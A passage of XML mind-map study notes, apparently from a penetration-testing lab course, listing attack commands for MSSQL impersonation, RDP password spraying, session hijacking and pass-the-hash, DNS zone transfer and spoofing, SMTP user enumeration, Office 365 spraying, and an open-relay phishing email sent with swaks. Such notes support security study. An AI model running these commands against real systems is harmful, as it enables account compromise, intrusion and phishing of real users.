<node TEXT="2&gt; SELECT IS_SRVROLEMEMBER(&apos;sysadmin&apos;)" ID="ID_60425201" CREATED="1793265924547" MODIFIED="1793265924943"/>
<node TEXT="3&gt; go" ID="ID_1649920576" CREATED="1793265929738" MODIFIED="1793265930186"/>
</node>
<node TEXT="Impersonating the SA User " FOLDED="true" ID="ID_24398522" CREATED="1793266011893" MODIFIED="1793266012380">
<node TEXT="1&gt; EXECUTE AS LOGIN = &apos;sa&apos;" ID="ID_1957563457" CREATED="1793266043482" MODIFIED="1793266044085"/>
<node TEXT="2&gt; SELECT SYSTEM_USER" ID="ID_14369482" CREATED="1793266051530" MODIFIED="1793266052274"/>
<node TEXT="3&gt; SELECT IS_SRVROLEMEMBER(&apos;sysadmin&apos;)" ID="ID_114073134" CREATED="1793266060139" MODIFIED="1793266060749"/>
<node TEXT="4&gt; GO" ID="ID_978726818" CREATED="1793266067556" MODIFIED="1793266068400"/>
</node>
<node TEXT="Note: It&apos;s recommended to run EXECUTE AS LOGIN within the master DB, because all users, by default, have access to that database. If a user you are trying to impersonate doesn&apos;t have access to the DB you are connecting to it will present an error. Try to move to the master DB using USE master." ID="ID_757672514" CREATED="1793266109134" MODIFIED="1793266110250"/>
<node TEXT="To revert the operation and return to our previous user, we can use the Transact-SQL statement REVERT" ID="ID_417198007" CREATED="1793266125908" MODIFIED="1793266126301"/>
<node TEXT="Note: If we find a user who is not sysadmin, we can still check if the user has access to other databases or linked servers." ID="ID_593920241" CREATED="1793266141350" MODIFIED="1793266142134"/>
</node>
<node TEXT="Communicate with Other Databases with MSSQL" FOLDED="true" ID="ID_845059778" CREATED="1793266199511" MODIFIED="1793266200322">
<node TEXT="Identify linked Servers in MSSQL" FOLDED="true" ID="ID_164816316" CREATED="1793266532070" MODIFIED="1793266534682">
<node TEXT="1&gt; SELECT srvname, isremote FROM sysservers 2&gt; GO" FOLDED="true" ID="ID_1202945567" CREATED="1793266914154" MODIFIED="1793266915208">
<node TEXT="1 means is a remote server, and 0 is a linked server" ID="ID_1002669780" CREATED="1793325035231" MODIFIED="1793325036966"/>
</node>
</node>
<node TEXT="identify the user used for the connection and its privileges" FOLDED="true" ID="ID_1052111034" CREATED="1793325172877" MODIFIED="1793325174890">
<node TEXT="1&gt; EXECUTE(&apos;select @@servername, @@version, system_user, is_srvrolemember(&apos;&apos;sysadmin&apos;&apos;)&apos;) AT [10.0.0.12\SQLEXPRESS] 2&gt; GO " ID="ID_124815421" CREATED="1793325195007" MODIFIED="1793325196119"/>
<node TEXT="Note: If we need to use quotes in our query to the linked server, we need to use single double quotes (&apos;&apos;, not &quot;) to escape the single quote. To run multiples commands at once we can divide them up with a semi colon (;)." ID="ID_1227480950" CREATED="1793325405106" MODIFIED="1793325435032"/>
<node TEXT="Read data from database or execute system commands with xp_cmdshell" ID="ID_1624412278" CREATED="1793325531965" MODIFIED="1793325549432"/>
</node>
</node>
</node>
<node TEXT="Attacking RDP" POSITION="bottom_or_right" ID="ID_757218312" CREATED="1793583671097" MODIFIED="1793583674152">
<node TEXT="Recon" ID="ID_237631156" CREATED="1793584271090" MODIFIED="1793584274640">
<node TEXT="By default, RDP uses port TCP/3389" ID="ID_171199435" CREATED="1793584278733" MODIFIED="1793584282520"/>
<node TEXT="nmap -Pn -p3389 192.168.2.143" ID="ID_17051098" CREATED="1793584297514" MODIFIED="1793584298504"/>
</node>
<node TEXT="Misconfigurations" ID="ID_1079003844" CREATED="1793584328526" MODIFIED="1793584329393">
<node TEXT="Password Spraying" ID="ID_668912332" CREATED="1793584640280" MODIFIED="1793584641867">
<node TEXT="crowbar -b rdp -s 192.168.220.142/32 -U users.txt -c &apos;password123&apos;" ID="ID_1421796237" CREATED="1793584666758" MODIFIED="1793584668565"/>
<node TEXT="hydra -L usernames.txt -p &apos;password123&apos; 192.168.2.143 rdp" ID="ID_1347772441" CREATED="1793584697184" MODIFIED="1793584698296"/>
</node>
</node>
<node TEXT="RDP Login" ID="ID_850041242" CREATED="1793585016009" MODIFIED="1793585017881">
<node TEXT="rdesktop -u admin -p password123 192.168.2.143" ID="ID_247278336" CREATED="1793585026676" MODIFIED="1793585028188"/>
</node>
<node TEXT="Protocol Specific Attacks" ID="ID_1904542687" CREATED="1793585396288" MODIFIED="1793585397533">
<node TEXT="RDP Session Hijacking" ID="ID_33421519" CREATED="1793585844445" MODIFIED="1793585846053">
<node TEXT="we are logged in as the user juurena (UserID = 2) who has Administrator privileges. Our goal is to hijack the user lewen (User ID = 4), who is also logged in via RDP" ID="ID_1379624203" CREATED="1793586593809" MODIFIED="1793586595507"/>
<node TEXT="" ID="ID_1313599201" CREATED="1793586640378" MODIFIED="1793586671329">
<hook URI="Screenshot%202026-11-02%20093053.png" SIZE="0.5217391" NAME="ExternalObject"/>
</node>
<node TEXT="need to have SYSTEM privileges and use the Microsoft tscon.exe" ID="ID_1213186055" CREATED="1793588270630" MODIFIED="1793588274067"/>
<node TEXT="by specifying which SESSION ID (4 for the lewen session in our example) we would like to connect to which session name (rdp-tcp#13, which is our current session)" ID="ID_1244146548" CREATED="1793588291801" MODIFIED="1793588292816">
<node TEXT="obtain SYSTEM privileges" ID="ID_1405568077" CREATED="1793588999915" MODIFIED="1793589008385">
<node TEXT="create a Windows service that, by default, will run as Local System and will execute any binary with SYSTEM privileges" ID="ID_705944855" CREATED="1793589093489" MODIFIED="1793589096804"/>
<node TEXT="" ID="ID_1141196890" CREATED="1793591984587" MODIFIED="1793592018539">
<hook URI="Screenshot%202026-11-02%20105104.png" SIZE="0.49382716" NAME="ExternalObject"/>
</node>
<node TEXT="Run the command: net start sessionhijack" ID="ID_1379780895" CREATED="1793592948277" MODIFIED="1793592957162"/>
<node TEXT="Note: This method no longer works on Server 2019" ID="ID_1948648613" CREATED="1793593016083" MODIFIED="1793593016979"/>
</node>
<node TEXT="tscon #{TARGET_SESSION_ID} /dest:#{OUR_SESSION_NAME}" ID="ID_1674029175" CREATED="1793588396935" MODIFIED="1793588398581"/>
</node>
</node>
<node TEXT="RDP Pass-the-Hash (PtH)" ID="ID_760557837" CREATED="1793593032687" MODIFIED="1793593034031">
<node TEXT="Must have:&#xa;Restricted Admin Mode" ID="ID_1096031146" CREATED="1793593425239" MODIFIED="1793593572093">
<node TEXT="disabled by default, should be enabled on the target host; otherwise, we will be prompted with the following error:" ID="ID_1929523003" CREATED="1793593446248" MODIFIED="1793593546037">
<node TEXT="" ID="ID_1467580913" CREATED="1793593475209" MODIFIED="1793593482517">
<hook URI="Screenshot%202026-11-02%20112426.png" SIZE="0.65717417" NAME="ExternalObject"/>
</node>
</node>
<node TEXT="can be enabled by adding a new registry key DisableRestrictedAdmin (REG_DWORD) under HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\Lsa" ID="ID_1852910982" CREATED="1793593534595" MODIFIED="1793593536282">
<node TEXT="Command: reg add HKLM\System\CurrentControlSet\Control\Lsa /t REG_DWORD /v DisableRestrictedAdmin /d 0x0 /f" ID="ID_294950393" CREATED="1793593610351" MODIFIED="1793593621972"/>
</node>
</node>
<node TEXT="xfreerdp /v:192.168.220.152 /u:lewen /pth:300FF5E89EF33F83A8146C10F5AB9BB9 (obsoleted)" ID="ID_1358529244" CREATED="1793593669526" MODIFIED="1793598224517"/>
</node>
<node TEXT=" CVE-2019-0708 (Blue Keep)" ID="ID_228158858" CREATED="1793598559762" MODIFIED="1793598568155">
<node TEXT="https://cwe.mitre.org/data/definitions/416.html" ID="ID_1160529557" CREATED="1793598756600" MODIFIED="1793598758602"/>
</node>
</node>
</node>
<node TEXT="Attacking DNS" POSITION="bottom_or_right" ID="ID_587077353" CREATED="1793598996613" MODIFIED="1793598999224">
<node TEXT="Enumeration" ID="ID_787498633" CREATED="1793599130269" MODIFIED="1793599131736">
<node TEXT="nmap -p53 -Pn -sV -sC 10.10.110.213" ID="ID_119209854" CREATED="1793599141549" MODIFIED="1793599143072"/>
</node>
<node TEXT="DNS Zone Transfer" ID="ID_97321368" CREATED="1793599169600" MODIFIED="1793599170475">
<node TEXT="Unless a DNS server is configured correctly (limiting which IPs can perform a DNS zone transfer), anyone can ask a DNS server for a copy of its zone information since DNS zone transfers do not require any authentication" ID="ID_1734655453" CREATED="1793682943515" MODIFIED="1793682946455"/>
<node TEXT="dig AXFR @ns1.inlanefreight.htb inlanefreight.htb" ID="ID_994275437" CREATED="1793685248617" MODIFIED="1793685249920">
<node TEXT="(thực hiện DNS Zone Transfer (AXFR) từ DNS server ns1.inlanefreight.htb nhằm lấy toàn bộ dữ liệu DNS của domain inlanefreight.htb)" ID="ID_849008704" CREATED="1793685289511" MODIFIED="1793685293616"/>
</node>
<node TEXT="fierce --domain zonetransfer.me" ID="ID_1645177120" CREATED="1793685348179" MODIFIED="1793685364266"/>
</node>
<node TEXT="Domain Takeovers &amp; Subdomain Enumeration" ID="ID_546012053" CREATED="1793685378821" MODIFIED="1793685380990">
<node TEXT="Domain takeover" ID="ID_1219186101" CREATED="1793685460958" MODIFIED="1793685462670">
<node TEXT="find an expired domain, then claim that domain to perform further attacks such as hosting malicious content on a website or sending a phishing email" ID="ID_428390349" CREATED="1793685492703" MODIFIED="1793685500074"/>
<node TEXT="subdomain takeover: occurs when a subdomain points to another domain using the CNAME record that does not currently exist. When we register this nonexistent domain, the subdomain points to the domain registered by us" ID="ID_95875366" CREATED="1793693667109" MODIFIED="1793693708485"/>
</node>
<node TEXT="Subdomain Enumeration" ID="ID_380172293" CREATED="1793685542382" MODIFIED="1793685724189">
<node TEXT="./subfinder -d inlanefreight.com -v " ID="ID_1003161057" CREATED="1793685733372" MODIFIED="1793685734506"/>
<node TEXT="dnsenum --dnsserver &lt;custom_dns_ip&gt; &lt;target_domain&gt;" ID="ID_968006496" CREATED="1793692525291" MODIFIED="1793692527092"/>
<node TEXT="" ID="ID_1316095295" CREATED="1793685915014" MODIFIED="1793685923041">
<hook URI="Screenshot%202026-11-03%20130507.png" SIZE="0.540054" NAME="ExternalObject"/>
</node>
<node TEXT="nslookup or host" ID="ID_1953214546" CREATED="1793686184268" MODIFIED="1793686185291">
<node TEXT="" ID="ID_694522229" CREATED="1793686228064" MODIFIED="1793686235897">
<hook URI="Screenshot%202026-11-03%20131021.png" SIZE="0.610998" NAME="ExternalObject"/>
<node TEXT="The support subdomain has an alias record pointing to an AWS S3 bucket. However, the URL https://support.inlanefreight.com shows a NoSuchBucket error indicating that the subdomain is potentially vulnerable to a subdomain takeover." ID="ID_946434374" CREATED="1793687052727" MODIFIED="1793687054750"/>
<node TEXT="" ID="ID_459394402" CREATED="1793687148009" MODIFIED="1793687155450">
<hook URI="Screenshot%202026-11-03%20132538.png" SIZE="1.0" NAME="ExternalObject"/>
</node>
</node>
</node>
<node TEXT="https://github.com/EdOverflow/can-i-take-over-xyz" ID="ID_1322667819" CREATED="1793687098119" MODIFIED="1793687100425"/>
</node>
</node>
<node TEXT="DNS Spoofing" ID="ID_1442249992" CREATED="1793687198075" MODIFIED="1793687199901">
<node TEXT="Local DNS Cache Poisoning (Ettercap/Bettercap)" ID="ID_553201438" CREATED="1793687247699" MODIFIED="1793687270642">
<node TEXT="Ettercap" ID="ID_349559440" CREATED="1793687308503" MODIFIED="1793687309929">
<node TEXT=" first edit the /etc/ettercap/etter.dns file to map the target domain name (e.g., inlanefreight.com) that we want to spoof and the attacker&apos;s IP address (e.g., 192.168.225.110) that we want to redirect a user to" ID="ID_372901575" CREATED="1793687418332" MODIFIED="1793687434628">
<node TEXT="" ID="ID_1911179769" CREATED="1793687484219" MODIFIED="1793687492197">
<hook URI="Screenshot%202026-11-03%20133117.png" SIZE="0.79893476" NAME="ExternalObject"/>
</node>
</node>
<node TEXT="scan for live hosts within the network by navigating to Hosts &gt; Scan for Hosts. Once completed, add the target IP address (e.g., 192.168.152.129) to Target1 and add a default gateway IP (e.g., 192.168.152.2) to Target2" ID="ID_1384857265" CREATED="1793687809129" MODIFIED="1793687811558"/>
<node TEXT="Activate dns_spoof attack by navigating to Plugins &gt; Manage Plugins" ID="ID_51161657" CREATED="1793687916130" MODIFIED="1793687916732"/>
</node>
</node>
</node>
<node TEXT="Enumeration Example:" ID="ID_885377214" CREATED="1793692001499" MODIFIED="1793692086324">
<node TEXT="" ID="ID_283200415" CREATED="1793692008045" MODIFIED="1793692014327">
<hook URI="Screenshot%202026-11-03%20144621.png" SIZE="0.9933775" NAME="ExternalObject"/>
</node>
<node TEXT="" ID="ID_603527950" CREATED="1793692289652" MODIFIED="1793692299305">
<hook URI="Screenshot%202026-11-03%20145110.png" SIZE="1.0" NAME="ExternalObject"/>
</node>
</node>
</node>
<node TEXT="Attacking Email Services" POSITION="bottom_or_right" ID="ID_611794851" CREATED="1793693813126" MODIFIED="1793693815752">
<node TEXT="By default, POP3 clients remove downloaded messages from the email server. However, we can typically configure a POP3 client to keep copies of downloaded messages on the server." ID="ID_1587339358" CREATED="1794203171007" MODIFIED="1794203186131"/>
<node TEXT="IMAP4 clients do not remove downloaded messages from the email server" ID="ID_962995264" CREATED="1794203319190" MODIFIED="1794203320016"/>
<node TEXT="" ID="ID_662624061" CREATED="1794203399830" MODIFIED="1794203406899">
<hook URI="Screenshot%202026-11-09%20124915.png" SIZE="0.6403415" NAME="ExternalObject"/>
</node>
<node TEXT="Enumeration" ID="ID_1256391569" CREATED="1794203428666" MODIFIED="1794203430647">
<node TEXT="use the Mail eXchanger (MX) DNS record to identify a mail server" ID="ID_1435550299" CREATED="1794203652114" MODIFIED="1794203654234"/>
<node TEXT="host" ID="ID_1295289311" CREATED="1794203669188" MODIFIED="1794203671080">
<node TEXT="host -t MX hackthebox.eu" ID="ID_574561670" CREATED="1794203686457" MODIFIED="1794203688981"/>
<node TEXT="host -t A mail1.inlanefreight.htb" ID="ID_1955392813" CREATED="1794203787481" MODIFIED="1794203788752"/>
</node>
<node TEXT="dig" ID="ID_1010629899" CREATED="1794203654713" MODIFIED="1794203658659">
<node TEXT="dig mx inlanefreight.com | grep &quot;MX&quot; | grep -v &quot;;&quot;" ID="ID_1230744903" CREATED="1794203713364" MODIFIED="1794203745845"/>
</node>
<node TEXT="https://mxtoolbox.com/" ID="ID_52834226" CREATED="1794203665114" MODIFIED="1794203666640"/>
<node TEXT="" ID="ID_1195228258" CREATED="1794278144744" MODIFIED="1794278152933">
<hook URI="Screenshot%202026-11-10%20093531.png" SIZE="0.85714287" NAME="ExternalObject"/>
</node>
<node TEXT="sudo nmap -Pn -sV -sC -p25,143,110,465,587,993,995 10.129.14.128" ID="ID_324437761" CREATED="1794318426471" MODIFIED="1794318427173"/>
<node TEXT="Misconfigurations" ID="ID_1092862722" CREATED="1794318479286" MODIFIED="1794318480433">
<node TEXT="VRFY Command" ID="ID_419495135" CREATED="1794318529277" MODIFIED="1794318540274">
<node TEXT="" ID="ID_697943901" CREATED="1794318540862" MODIFIED="1794318550714">
<hook URI="Screenshot%202026-11-10%20204823.png" SIZE="0.7643312" NAME="ExternalObject"/>
</node>
</node>
<node TEXT="EXPN Command" ID="ID_1412981618" CREATED="1794318582117" MODIFIED="1794318583112">
<node TEXT=" when used with a distribution list, it will list all users on that list" ID="ID_1591070496" CREATED="1794318595869" MODIFIED="1794318596807"/>
<node TEXT="" ID="ID_741049474" CREATED="1794318612942" MODIFIED="1794318619271">
<hook URI="Screenshot%202026-11-10%20205007.png" SIZE="1.0" NAME="ExternalObject"/>
</node>
</node>
<node TEXT="RCPT TO Command" ID="ID_609555771" CREATED="1794318626757" MODIFIED="1794318628095">
<node TEXT="" ID="ID_726385100" CREATED="1794318643765" MODIFIED="1794318651088">
<hook URI="Screenshot%202026-11-10%20205038.png" SIZE="1.0" NAME="ExternalObject"/>
</node>
<node TEXT="identifies the recipient of the email message to send to" ID="ID_1174575797" CREATED="1794318675054" MODIFIED="1794318681399"/>
</node>
<node TEXT="USER Command" ID="ID_1771942741" CREATED="1794318695533" MODIFIED="1794318696343">
<node TEXT="" ID="ID_1827384622" CREATED="1794318730941" MODIFIED="1794318737480">
<hook URI="Screenshot%202026-11-10%20205202.png" SIZE="1.0" NAME="ExternalObject"/>
</node>
</node>
<node TEXT=" smtp-user-enum" ID="ID_1081577586" CREATED="1794318966124" MODIFIED="1794318966807">
<node TEXT="-M  specify the enumeration mode,followed by VRFY, EXPN, or RCPT" ID="ID_552776798" CREATED="1794318998796" MODIFIED="1794319016181"/>
<node TEXT="-U a file containing the list of users" ID="ID_1184225108" CREATED="1794319029356" MODIFIED="1794319035086"/>
<node TEXT="-D add the domain for the email address" ID="ID_553815004" CREATED="1794319047603" MODIFIED="1794319049950"/>
<node TEXT="-t specify the target" ID="ID_389901282" CREATED="1794319085612" MODIFIED="1794319087261"/>
<node TEXT="" ID="ID_375782695" CREATED="1794319109428" MODIFIED="1794319122783">
<hook URI="Screenshot%202026-11-10%20205822.png" SIZE="0.7425743" NAME="ExternalObject"/>
</node>
</node>
</node>
<node TEXT="Cloud Enumeration" ID="ID_1086114714" CREATED="1794319172203" MODIFIED="1794319174150">
<node TEXT="O365 Spray" ID="ID_1067661210" CREATED="1794319210971" MODIFIED="1794319221797">
<node TEXT="python3 o365spray.py --validate --domain msplaintext.xyz" ID="ID_1649776274" CREATED="1794319229387" MODIFIED="1794319230758"/>
<node TEXT="python3 o365spray.py --enum -U users.txt --domain msplaintext.xyz       " ID="ID_992080263" CREATED="1794319240651" MODIFIED="1794319249709"/>
</node>
</node>
</node>
<node TEXT="Password Attacks" ID="ID_280207036" CREATED="1794319282803" MODIFIED="1794319284700">
<node TEXT="Hydra" ID="ID_210309363" CREATED="1794319304003" MODIFIED="1794319348958">
<node TEXT="hydra -L users.txt -p &apos;Company01!&apos; -f 10.10.110.20 pop3" ID="ID_963744518" CREATED="1794319349579" MODIFIED="1794319350910"/>
<node TEXT="hydra -l &quot;marlin@inlanefreight.htb&quot; -P passwords.list -f 10.10.110.20 pop3" ID="ID_959310197" CREATED="1794320732622" MODIFIED="1794320873984"/>
</node>
<node TEXT=" o365spray/MailSniper" ID="ID_1432955202" CREATED="1794319368595" MODIFIED="1794319377093">
<node TEXT="for Microsoft Office 365" ID="ID_701581509" CREATED="1794319389771" MODIFIED="1794319392021"/>
<node TEXT="python3 o365spray.py --spray -U usersfound.txt -p &apos;March2022!&apos; --count 1 --lockout 1 --domain msplaintext.xyz" ID="ID_1812398057" CREATED="1794319429954" MODIFIED="1794319430869"/>
</node>
<node TEXT="CredKing" ID="ID_1924318625" CREATED="1794319393282" MODIFIED="1794319396036">
<node TEXT="for Gmail or Okta" ID="ID_677794762" CREATED="1794319396362" MODIFIED="1794319405701"/>
</node>
</node>
<node TEXT="Protocol Specifics Attacks" ID="ID_1551144626" CREATED="1794319441914" MODIFIED="1794319442774">
<node TEXT="Open Relay" ID="ID_383384591" CREATED="1794319450554" MODIFIED="1794319451605">
<node TEXT="SMTP server improperly configured and allows an unauthenticated email relay, masks the source of the messages and makes it look like the mail originated from that open relay server" ID="ID_1803703352" CREATED="1794319563513" MODIFIED="1794319960363"/>
<node TEXT="nmap -p25 -Pn --script smtp-open-relay 10.10.11.213" ID="ID_1448480087" CREATED="1794319665882" MODIFIED="1794319668011"/>
<node TEXT="use any mail client to connect to the mail server and send our email" ID="ID_370057343" CREATED="1794319674210" MODIFIED="1794319674731">
<node TEXT="swaks --from notifications@inlanefreight.com --to employees@inlanefreight.com --header &apos;Subject: Company Notification&apos; --body &apos;Hi All, we want to hear from you! Please complete the following survey. http://mycustomphishinglink.com/&apos; --server 10.10.11.213" ID="ID_884934878" CREATED="1794319682346" MODIFIED="1794319683595"/>
</node>
</node>
</node>
<node TEXT="CVE-2020-7247" ID="ID_1677515033" CREATED="1794330907898" MODIFIED="1794330910047">
<node TEXT="discovered in OpenSMTPD up to version 6.6.2 service was in 2020" ID="ID_132621543" CREATED="1794330927458" MODIFIED="1794330928941"/>
</node>
</node>
</node>
</map>
